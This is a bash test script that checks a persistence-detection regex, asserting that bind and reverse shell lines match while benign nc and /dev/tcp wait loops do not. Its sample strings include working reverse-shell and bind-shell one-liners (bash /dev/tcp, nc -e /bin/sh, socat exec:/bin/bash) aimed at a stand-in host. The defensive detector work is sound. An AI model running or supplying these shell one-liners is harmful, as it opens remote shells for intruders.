#!/usr/bin/env bash
# 100-persistence.sh LISTEN_RE: listeners and shell servers match; clients (wait loops) and host names with "-l" do not.
REPO=$(cd "$(dirname "$0")/../.." && pwd)
pass=0 fail=0
eq() { if [[ $2 == "$3" ]]; then pass=$((pass+1)); else fail=$((fail+1)); echo "FAIL $1: want '$2' got '$3'"; fi; }
eval "$(grep -E "^LISTEN_RE=" "$REPO/100-persistence.sh")"
m() { grep -Eq "$LISTEN_RE" <<<"$1" && echo yes || echo no; }
eq "nc -lvnp 4444" yes "$(m 'ExecStart=/bin/nc -lvnp 4444')"
eq "nc.traditional -l -p 31337 -e /bin/sh" yes "$(m 'nc.traditional -l -p 31337 -e /bin/sh')"
eq "ncat --listen" yes "$(m '/usr/bin/ncat --listen 9001 --sh-exec /bin/bash')"
eq "ncat -c" yes "$(m 'ncat 10.0.0.9 443 -c bash')"
eq "nc host port -e" yes "$(m 'nc 203.0.113.5 9001 -e /bin/sh')"
eq "socat TCP-LISTEN" yes "$(m 'socat TCP-LISTEN:7777,fork EXEC:/bin/sh')"
eq "socat tcp4-listen" yes "$(m 'socat tcp4-listen:8000,reuseaddr,fork -')"
eq "socat to EXEC (reverse)" yes "$(m 'socat tcp:203.0.113.5:4444 exec:/bin/bash,pty')"
eq "bash -i >& /dev/tcp" yes "$(m 'bash -i >& /dev/tcp/203.0.113.5/4444 0>&1')"
eq "exec 5<>/dev/tcp; cat <&5 | sh" yes "$(m 'exec 5<>/dev/tcp/203.0.113.5/80; cat <&5 | sh >&5')"
eq "wait loop: until nc -z db-live 5432" no "$(m "ExecStartPre=/bin/sh -c 'until nc -z db-live 5432; do sleep 1; done'")"
eq "wait loop: nc -z -w 2 cache-lb 6379" no "$(m 'ExecStartPre=/usr/bin/nc -z -w 2 cache-lb 6379')"
eq "wait loop: until </dev/tcp/db/5432" no "$(m "ExecStartPre=/bin/bash -c 'until </dev/tcp/db/5432; do sleep 1; done'")"
eq "socat as a client to a unix socket" no "$(m 'socat - UNIX-CONNECT:/run/app.sock')"
echo "listen-re: $pass passed, $fail failed"; (( fail == 0 ))
